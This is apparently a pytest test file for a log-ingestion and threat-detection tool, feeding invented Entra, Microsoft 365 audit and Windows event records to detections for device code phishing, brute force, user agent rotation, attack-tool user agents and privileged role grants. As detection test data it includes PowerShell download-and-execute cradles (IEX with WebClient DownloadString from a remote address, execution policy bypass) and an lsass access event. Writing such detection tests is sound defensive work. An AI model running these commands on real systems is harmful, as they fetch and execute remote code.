"""Log shapes that real exports use, and the detections they feed.

Covers Azure Monitor diagnostic exports of Entra logs, Microsoft 365 audit records
from the Management Activity API, and Windows events saved as XML, plus device code
sign-ins, attack tool user agents, user agent rotation, privileged app role grants,
and PowerShell that downloads code written out on the command line.

Each attack has a benign look-alike that must stay quiet. Every value is invented.
"""

from __future__ import annotations

import base64
import json
from datetime import datetime, timedelta
from pathlib import Path

import pytest

from huntwright.detect.native import inline_powershell_reasons
from huntwright.detect.run import StoredAlert, packaged_rules_dir, run_detections
from huntwright.ingest.normalize import normalize
from huntwright.ingest.read import ReadError, iter_records
from huntwright.ingest.run import ingest_paths
from huntwright.store import CaseStore

DAY = datetime(2026, 12, 7, 0, 0, 0)
TENANT = "/tenants/00000000-0000-4000-8000-000000000001/providers/Microsoft.aadiam"


def _iso(value: datetime) -> str:
    return value.strftime("%Y-%m-%dT%H:%M:%S.%f") + "0Z"


def _write(path: Path, rows: list[dict]) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text("".join(json.dumps(row) + "\n" for row in rows), encoding="utf-8")


def _diagnostic_signin(
    when: datetime,
    upn: str,
    ip: str,
    code: str,
    *,
    created: datetime | None = None,
    agent: str = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Edge/120.0",
    protocol: str = "none",
    request: str = "req-1",
) -> dict:
    return {
        "time": _iso(when),
        "resourceId": TENANT,
        "operationName": "Sign-in activity",
        "category": "SignInLogs",
        "resultType": code,
        "callerIpAddress": ip,
        "identity": "Display Name Only",
        "properties": {
            "id": request,
            "createdDateTime": _iso(created or when),
            "userPrincipalName": upn,
            "ipAddress": ip,
            "appDisplayName": "Office 365",
            "status": {"errorCode": int(code)},
            "userAgent": agent,
            "authenticationProtocol": protocol,
        },
    }


def _diagnostic_graph(when: datetime, ip: str, agent: str) -> dict:
    return {
        "time": _iso(when),
        "resourceId": TENANT,
        "operationName": "Microsoft Graph Activity",
        "category": "MicrosoftGraphActivityLogs",
        "callerIpAddress": ip,
        "properties": {
            "requestMethod": "GET",
            "responseStatusCode": 200,
            "ipAddress": ip,
            "userAgent": agent,
            "requestUri": "https://graph.microsoft.com/v1.0/servicePrincipals?$top=999",
            "appId": "00000000-0000-4000-8000-00000000aaaa",
        },
    }


def _diagnostic_role_grant(when: datetime, actor: str, permission: str) -> dict:
    return {
        "time": _iso(when),
        "resourceId": TENANT,
        "operationName": "Add app role assignment to service principal",
        "category": "AuditLogs",
        "identity": actor,
        "properties": {
            "operationName": "Add app role assignment to service principal",
            "activityDisplayName": "Add app role assignment to service principal",
            "activityDateTime": _iso(when),
            "category": "ApplicationManagement",
            "result": "success",
            "loggedByService": "Core Directory",
            "initiatedBy": {"app": {"displayName": actor, "servicePrincipalId": f"sp-{actor}"}},
            "targetResources": [
                {
                    "displayName": "Microsoft Graph",
                    "type": "ServicePrincipal",
                    "modifiedProperties": [
                        {"displayName": "AppRole.Value", "oldValue": None, "newValue": f'"{permission}"'}
                    ],
                }
            ],
        },
    }


def _ual(when: datetime, operation: str, user: str, ip: str, **extra: object) -> dict:
    record: dict[str, object] = {
        "CreationTime": when.strftime("%Y-%m-%dT%H:%M:%S"),
        "Id": f"ual-{when.timestamp()}-{user}",
        "Operation": operation,
        "RecordType": 15,
        "ResultStatus": "Success",
        "Workload": "AzureActiveDirectory",
        "ClientIP": ip,
        "UserId": user,
    }
    record.update(extra)
    return record


def _event_xml(when: datetime, host: str, command: str, parent: str) -> str:
    return (
        "<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'><System>"
        "<Provider Name='Microsoft-Windows-Security-Auditing'/><EventID>4688</EventID>"
        f"<TimeCreated SystemTime='{_iso(when)}'/><EventRecordID>1</EventRecordID>"
        f"<Channel>Security</Channel><Computer>{host}</Computer></System><EventData>"
        "<Data Name='SubjectUserName'>operator</Data>"
        "<Data Name='NewProcessName'>C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe</Data>"
        f"<Data Name='CommandLine'>{command}</Data>"
        f"<Data Name='ParentProcessName'>{parent}</Data></EventData></Event>"
    )


def _records(path: Path) -> tuple[list[dict], list[ReadError]]:
    records: list[dict] = []
    errors: list[ReadError] = []
    for item in iter_records(path):
        if isinstance(item, ReadError):
            errors.append(item)
        else:
            records.append(item[1])
    return records, errors


# Ingest


def test_diagnostic_sign_in_uses_properties_and_envelope_time() -> None:
    created = DAY + timedelta(hours=9)
    first = normalize(
        _diagnostic_signin(
            DAY + timedelta(hours=9, minutes=1), "pat@example.com", "198.51.100.7", "500121", created=created
        ),
        Path("export.json"),
        1,
    )
    second = normalize(
        _diagnostic_signin(
            DAY + timedelta(hours=9, minutes=2), "pat@example.com", "198.51.100.7", "500121", created=created
        ),
        Path("export.json"),
        2,
    )
    assert first is not None and second is not None
    assert first.log_service == "signinlogs"
    assert first.event_category == "authentication"
    # identity in the envelope is a display name, never the account.
    assert first.user_name == "pat@example.com"
    assert first.source_ip == "198.51.100.7"
    assert first.event_code == "500121"
    assert first.event_outcome == "failure"
    # Each MFA attempt keeps the request's creation time; only the envelope tells them apart.
    assert first.event_time is not None and second.event_time is not None
    assert first.event_time != second.event_time
    assert first.event_time.minute == 1


def _graph_signin(when: datetime, upn: str, ip: str, code: int) -> dict:
    """A sign-in as Microsoft Graph's /auditLogs/signIns returns it."""
    return {
        "id": f"{upn}-{when.timestamp()}",
        "createdDateTime": _iso(when),
        "userPrincipalName": upn,
        "appDisplayName": "Office 365",
        "clientAppUsed": "Browser",
        "ipAddress": ip,
        "status": {"errorCode": code, "failureReason": "Other."},
    }


def test_graph_sign_in_has_the_action_and_code_of_a_sentinel_one() -> None:
    sentinel = {
        "TimeGenerated": _iso(DAY),
        "Type": "SigninLogs",
        "OperationName": "Sign-in activity",
        "ResultType": "50126",
        "UserPrincipalName": "alex@contoso.com",
        "IPAddress": "198.51.100.20",
        "ClientAppUsed": "Browser",
    }
    one = normalize(_graph_signin(DAY, "alex@contoso.com", "198.51.100.20", 50126), Path("entra/signins.json"), 1)
    two = normalize(sentinel, Path("SigninLogs.jsonl"), 1)
    ok = normalize(_graph_signin(DAY, "alex@contoso.com", "198.51.100.20", 0), Path("entra/signins.json"), 2)
    assert one is not None and two is not None and ok is not None
    for field in ("event_action", "event_code", "event_outcome", "log_service", "event_category"):
        assert getattr(one, field) == getattr(two, field), field
    assert (one.event_action, one.event_code, one.event_outcome) == ("Sign-in activity (Browser)", "50126", "failure")
    assert (ok.event_code, ok.event_outcome) == ("0", "success")
    odd = _graph_signin(DAY, "alex@contoso.com", "198.51.100.20", 0)
    odd["status"] = {"errorCode": {"nested": True}}
    bad = normalize(odd, Path("entra/signins.json"), 3)
    assert bad is not None and bad.event_code is None


def test_mfa_interrupts_in_a_graph_export_are_not_spray_failures(tmp_path: Path) -> None:
    def case(name: str, code: int) -> list[str]:
        rows = [
            _graph_signin(DAY + timedelta(seconds=20 * index), f"user{index}@contoso.com", "198.51.100.77", code)
            for index in range(30)
        ]
        path = tmp_path / name / "entra" / "signins.json"
        path.parent.mkdir(parents=True)
        path.write_text(json.dumps({"value": rows}), encoding="utf-8")
        with CaseStore(tmp_path / name / "case.duckdb") as store:
            ingest_paths(store, [path])
            run_detections(store, packaged_rules_dir())
            found = store.execute("SELECT DISTINCT analytic_id FROM alerts ORDER BY 1").fetchall()
        return [row[0] for row in found]

    assert "HW-SPRAY-002" in case("wrong-password", 50126)
    # 50074 is "MFA required": the password was right and the user was asked for more.
    assert not [name for name in case("interrupted", 50074) if name.startswith("HW-SPRAY")]


def test_diagnostic_graph_and_audit_categories_map_to_their_tables() -> None:
    graph = normalize(_diagnostic_graph(DAY, "203.0.113.20", "azurehound/v2.1.8"), Path("graph.json"), 1)
    audit = normalize(_diagnostic_role_grant(DAY, "AutomationApp", "User.Read.All"), Path("audit.json"), 1)
    assert graph is not None and audit is not None
    assert graph.log_service == "graph"
    assert graph.user_agent == "azurehound/v2.1.8"
    assert audit.log_service == "auditlogs"
    assert audit.event_action == "Add app role assignment to service principal"


def test_ual_sign_in_outcome_comes_from_the_operation() -> None:
    record = _ual(
        DAY,
        "UserLoginFailed",
        "pat@example.com",
        "198.51.100.7",
        ErrorNumber="50126",
        ExtendedProperties=[{"Name": "UserAgent", "Value": "Mozilla/5.0 (X11; Linux x86_64) Firefox/120.0"}],
    )
    event = normalize(record, Path("audit.json"), 1)
    assert event is not None
    # ResultStatus "Success" describes the audit write, not the sign-in.
    assert event.event_outcome == "failure"
    assert event.log_service == "signinlogs"
    assert event.event_code == "50126"
    assert event.user_agent == "Mozilla/5.0 (X11; Linux x86_64) Firefox/120.0"
    assert event.event_time == DAY


def test_ual_directory_audit_and_other_workloads() -> None:
    directory = normalize(
        _ual(DAY, "Update application - Certificates and secrets management", "pat@example.com", "", RecordType=8),
        Path("audit.json"),
        1,
    )
    mailbox = normalize(
        _ual(DAY, "MailItemsAccessed", "pat@example.com", "198.51.100.7", Workload="Exchange", RecordType=50),
        Path("audit.json"),
        2,
    )
    assert directory is not None and mailbox is not None
    assert directory.log_service == "auditlogs"
    assert mailbox.log_service == "unifiedaudit"


def test_ual_extended_properties_are_bounded() -> None:
    noise = [{"Name": f"Field{index}", "Value": "x"} for index in range(200)]
    record = _ual(
        DAY,
        "UserLoggedIn",
        "pat@example.com",
        "198.51.100.7",
        ExtendedProperties=[*noise, {"Name": "UserAgent", "Value": "late"}],
    )
    event = normalize(record, Path("audit.json"), 1)
    assert event is not None
    assert event.event_outcome == "success"
    assert event.user_agent != "late"


def test_xml_events_are_read(tmp_path: Path) -> None:
    path = tmp_path / "security.xml"
    path.write_text(
        _event_xml(DAY, "ws1", "powershell -Command Get-Date", "C:\\Windows\\explorer.exe") + "\n", encoding="utf-8"
    )
    records, errors = _records(path)
    assert errors == []
    assert len(records) == 1
    record = records[0]
    assert record["EventID"] == "4688"
    assert record["Computer"] == "ws1"
    assert record["CommandLine"] == "powershell -Command Get-Date"
    assert str(record["TimeGenerated"]).startswith("2026-12-07T00:00:00")
    event = normalize(record, path, 1)
    assert event is not None
    assert event.process_command_line == "powershell -Command Get-Date"
    assert event.host_name == "ws1"


def test_xml_channel_picks_the_service() -> None:
    sysmon = {"EventID": "1", "Channel": "Microsoft-Windows-Sysmon/Operational", "TimeGenerated": _iso(DAY)}
    system = {"EventID": "7036", "Channel": "System", "TimeGenerated": _iso(DAY)}
    # A channel Sigma has no service name for keeps the generic service.
    other = {"EventID": "1", "Channel": "Microsoft-Windows-Example/Operational", "TimeGenerated": _iso(DAY)}
    first = normalize(sysmon, Path("events.xml"), 1)
    second = normalize(system, Path("events.xml"), 2)
    third = normalize(other, Path("events.xml"), 3)
    assert first is not None and second is not None and third is not None
    assert first.log_service == "sysmon"
    assert second.log_service == "system"
    assert third.log_service == "event"


def _bare_event_xml(provider: str, code: str, data: dict[str, str]) -> str:
    """Event XML with no Channel element, as trimmed or hand-made exports have it."""
    fields = "".join(f"<Data Name='{name}'>{value}</Data>" for name, value in data.items())
    return (
        "<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'><System>"
        f"<Provider Name='{provider}'/><EventID>{code}</EventID>"
        f"<TimeCreated SystemTime='{_iso(DAY)}'/><Computer>ws1</Computer></System>"
        f"<EventData>{fields}</EventData></Event>"
    )


def test_xml_without_a_channel_is_named_by_its_provider(tmp_path: Path) -> None:
    path = tmp_path / "events.xml"
    lsass = {
        "SourceImage": "C:\\Temp\\tool.exe",
        "TargetImage": "C:\\Windows\\System32\\lsass.exe",
        "SourceUser": "CORP\\jsmith",
        "GrantedAccess": "0x1FFFFF",
    }
    path.write_text(
        "<Events>"
        + _bare_event_xml("Microsoft-Windows-Sysmon", "10", lsass)
        + _bare_event_xml("Microsoft-Windows-Sysmon", "22", {"QueryName": "c2.example", "User": "CORP\\jsmith"})
        + _bare_event_xml("Microsoft-Windows-Security-Auditing", "4688", {"CommandLine": "whoami"})
        + _bare_event_xml("Microsoft-Windows-Example", "7", {"Detail": "x"})
        + _bare_event_xml("Microsoft-Windows-Example", "8", {"Detail": "y"}).replace(
            "<Computer>", "<Channel/><Computer>"
        )
        + _bare_event_xml("Microsoft-Windows-Sysmon", "1", {"Image": "a.exe"}).replace(
            "<Computer>", "<Channel>Application</Channel><Computer>"
        )
        + "</Events>",
        encoding="utf-8",
    )
    records, errors = _records(path)
    assert errors == []
    events = [normalize(record, path, index) for index, record in enumerate(records, 1)]
    assert all(event is not None for event in events)
    kinds = [(e.event_provider, e.log_product, e.log_service) for e in events if e is not None]
    assert kinds == [
        ("windows", "windows", "sysmon"),
        ("windows", "windows", "sysmon"),
        ("windows", "windows", "security"),
        # A provider that is not listed is still a Windows event, never an Azure table.
        ("windows", "windows", "event"),
        ("windows", "windows", "event"),
        # A channel the event states is kept over the provider's usual one.
        ("windows", "windows", "application"),
    ]
    access, dns = events[0], events[1]
    assert access is not None and dns is not None
    assert access.user_name == "jsmith" and access.event_action == "process access 0x1fffff"
    assert access.target_resource == "C:\\Windows\\System32\\lsass.exe"
    assert dns.user_name == "jsmith" and dns.dns_question == "c2.example" and dns.event_category == "network"
    with CaseStore(tmp_path / "case.duckdb") as store:
        ingest_paths(store, [path])
        run_detections(store, packaged_rules_dir())
        assert store.execute("SELECT analytic_id FROM alerts").fetchall() == [("sigma:hw-lsass-access",)]


def test_record_cannot_name_its_own_table() -> None:
    record = _ual(DAY, "MailItemsAccessed", "pat@example.com", "198.51.100.7", Workload="Exchange")
    record["_huntwright_table"] = "Anything"
    event = normalize(record, Path("audit.json"), 1)
    assert event is not None
    assert event.log_service == "unifiedaudit"


def test_xml_events_split_across_lines_and_documents(tmp_path: Path) -> None:
    path = tmp_path / "export.xml"
    one = _event_xml(DAY, "ws1", "a", "b")
    two = _event_xml(DAY, "ws2", "c", "d").replace("><", ">\n<")
    path.write_text('<?xml version="1.0"?>\n<Events>' + one + two + "</Events>\n", encoding="utf-8")
    records, errors = _records(path)
    assert errors == []
    assert [record["Computer"] for record in records] == ["ws1", "ws2"]


def test_xml_refuses_dtd_and_reports_bad_events(tmp_path: Path) -> None:
    path = tmp_path / "bad.xml"
    good = _event_xml(DAY, "ws1", "a", "b")
    dtd = '<Event><!DOCTYPE x [<!ENTITY a "aaaa">]><System><EventID>1</EventID></System></Event>'
    broken = "<Event><System><EventID>1</System></Event>"
    missing = "<Event><System><Computer>ws9</Computer></System></Event>"
    path.write_text("\n".join([dtd, broken, missing, good]) + "\n", encoding="utf-8")
    records, errors = _records(path)
    assert [record["Computer"] for record in records] == ["ws1"]
    assert sorted(error.error for error in errors) == ["xml", "xml_dtd", "xml_no_event_id"]


def test_xml_event_over_size_limit_is_rejected(tmp_path: Path) -> None:
    path = tmp_path / "huge.xml"
    filler = "x" * (9 * 1024 * 1024)
    path.write_text(
        _event_xml(DAY, "ws1", filler, "b") + "\n" + _event_xml(DAY, "ws2", "a", "b") + "\n", encoding="utf-8"
    )
    records, errors = _records(path)
    assert [record["Computer"] for record in records] == ["ws2"]
    assert [error.error for error in errors] == ["line_too_large"]


# Detection


def _encode(script: str) -> str:
    return base64.b64encode(script.encode("utf-16-le")).decode("ascii")


def test_inline_powershell_reasons() -> None:
    download_bypass = (
        "powershell -ExecutionPolicy Bypass -Command "
        "\"(New-Object System.Net.WebClient).DownloadString('https://198.51.100.9/a')\""
    )
    assert inline_powershell_reasons(download_bypass, "cmd.exe") == ["downloads with the execution policy bypassed"]
    download_run = "powershell -nop -c \"IEX (New-Object Net.WebClient).DownloadString('https://198.51.100.9/a')\""
    assert "downloads and runs code" in inline_powershell_reasons(download_run, "explorer.exe")
    # Downloading a file with no bypass, hiding, or running is routine admin work.
    fetch = "powershell -Command Invoke-WebRequest https://example.com/tool.zip -OutFile tool.zip"
    assert inline_powershell_reasons(fetch, "explorer.exe") == []
    # A risky parent alone is not enough for a readable command.
    assert inline_powershell_reasons("powershell -Command Get-Date", "winword.exe") == []
    # An encoded command is judged on its decoded payload elsewhere, never by its wrapper.
    wrapped = f"powershell -ExecutionPolicy Bypass -EncodedCommand {_encode('Write-Host hi')} DownloadString"
    assert inline_powershell_reasons(wrapped, "cmd.exe") == []


@pytest.fixture(scope="module")
def detected(tmp_path_factory: pytest.TempPathFactory) -> list[StoredAlert]:
    logs = tmp_path_factory.mktemp("logs")
    start = DAY + timedelta(hours=10)

    signins: list[dict] = []
    # Device code phishing: one success through the device code flow.
    signins.append(
        _diagnostic_signin(start, "victim@example.com", "203.0.113.30", "0", protocol="deviceCode", request="dc-1")
    )
    # Benign: ordinary interactive successes.
    signins.extend(
        _diagnostic_signin(
            start + timedelta(minutes=index), "user@example.com", "198.51.100.40", "0", request=f"ok-{index}"
        )
        for index in range(3)
    )
    _write(logs / "entra-diagnostic.json", signins)

    agents = [
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/120.0",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) Safari/605.1.15",
        "Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) Mobile/15E148",
        "Mozilla/5.0 (Linux; Android 14; Pixel 8) Chrome/120.0 Mobile",
        "Mozilla/5.0 (X11; Ubuntu; Linux x86_64) Firefox/120.0",
    ]
    ual: list[dict] = []
    # User agent rotation: one user, one address, five operating systems in under a minute.
    for index, agent in enumerate(agents):
        ual.append(
            _ual(
                start + timedelta(seconds=10 * index),
                "UserLoginFailed",
                "target@example.com",
                "203.0.113.31",
                ErrorNumber="50126",
                ExtendedProperties=[{"Name": "UserAgent", "Value": agent}],
            )
        )
    # Benign: a person on a laptop and a phone from the office address.
    for index, agent in enumerate(agents[:3:2]):
        ual.append(
            _ual(
                start + timedelta(minutes=index),
                "UserLoggedIn",
                "staff@example.com",
                "198.51.100.41",
                ExtendedProperties=[{"Name": "UserAgent", "Value": agent}],
            )
        )
    # Benign: four people behind one office address, each on their own system.
    for index, agent in enumerate(agents[:4]):
        ual.append(
            _ual(
                start + timedelta(minutes=index),
                "UserLoggedIn",
                f"office{index}@example.com",
                "198.51.100.42",
                ExtendedProperties=[{"Name": "UserAgent", "Value": agent}],
            )
        )
    # Brute force: 22 failures for one account from one address in 22 minutes.
    ual.extend(
        _ual(
            start + timedelta(minutes=index),
            "UserLoginFailed",
            "single@example.com",
            "203.0.113.33",
            ErrorNumber="50126",
        )
        for index in range(22)
    )
    _write(logs / "o365-management.json", ual)

    graph = [
        _diagnostic_graph(start + timedelta(seconds=index), "203.0.113.32", "azurehound/v2.1.8") for index in range(3)
    ]
    graph.extend(
        _diagnostic_graph(start + timedelta(seconds=index), "198.51.100.43", "Mozilla/5.0 (Windows NT 10.0) Edge/120.0")
        for index in range(3)
    )
    _write(logs / "graph-diagnostic.json", graph)

    _write(
        logs / "audit-diagnostic.json",
        [
            _diagnostic_role_grant(start, "RogueApp", "RoleManagement.ReadWrite.Directory"),
            _diagnostic_role_grant(start, "ReportingApp", "User.Read.All"),
        ],
    )

    events = [
        _event_xml(
            start,
            "ws-attack",
            "powershell -ExecutionPolicy Bypass -Command "
            "&quot;(New-Object System.Net.WebClient).DownloadString('https://198.51.100.9/a')&quot;",
            "C:\\Windows\\System32\\cmd.exe",
        ),
        _event_xml(
            start,
            "ws-admin",
            "powershell -ExecutionPolicy Bypass -File C:\\Scripts\\backup.ps1",
            "C:\\Windows\\System32\\svchost.exe",
        ),
        _event_xml(
            start,
            "ws-fetch",
            "powershell -Command Invoke-WebRequest https://example.com/tool.zip -OutFile C:\\Temp\\tool.zip",
            "C:\\Windows\\explorer.exe",
        ),
    ]
    (logs / "security.xml").write_text("\n".join(events) + "\n", encoding="utf-8")

    db = tmp_path_factory.mktemp("case") / "case.duckdb"
    store = CaseStore(db)
    ingest_paths(store, [logs])
    report, alerts = run_detections(store, packaged_rules_dir())
    store.close()
    assert report.rule_errors == []
    return alerts


def _by(alerts: list[StoredAlert], analytic: str) -> list[StoredAlert]:
    return [alert for alert in alerts if alert.analytic_id == analytic]


def _values(alert: StoredAlert, kind: str) -> set[str]:
    return {entity.value for entity in alert.entities if entity.type == kind}


def test_device_code_sign_in(detected: list[StoredAlert]) -> None:
    found = _by(detected, "HW-DEVICECODE-001")
    assert len(found) == 1
    assert found[0].severity == "medium"
    assert _values(found[0], "user") == {"victim@example.com"}


def test_user_agent_rotation(detected: list[StoredAlert]) -> None:
    found = _by(detected, "HW-UA-001")
    assert len(found) == 1
    assert _values(found[0], "user") == {"target@example.com"}
    assert "5 operating systems" in found[0].description


def test_attack_tool_user_agent(detected: list[StoredAlert]) -> None:
    found = _by(detected, "HW-TOOL-001")
    assert len(found) == 1
    assert _values(found[0], "ip") == {"203.0.113.32"}
    assert "azurehound" in found[0].description


def test_privileged_app_role_grant(detected: list[StoredAlert]) -> None:
    # Only the grant of a directory write permission is reported, not the read-only one.
    found = _by(detected, "sigma:hw-privileged-app-role")
    assert len(found) == 1
    assert found[0].severity == "high"


def test_brute_force_against_one_account_is_named_as_such(detected: list[StoredAlert]) -> None:
    found = _by(detected, "HW-SPRAY-002")
    assert [alert.title for alert in found] == ["Brute force against one account"]
    assert found[0].techniques == ["T1110.001"]


def test_inline_powershell_download(detected: list[StoredAlert]) -> None:
    found = _by(detected, "HW-PS-001")
    assert [_values(alert, "host") for alert in found] == [{"ws-attack"}]
    assert found[0].title == "PowerShell that downloads or runs code"
    assert "execution policy bypassed" in found[0].description
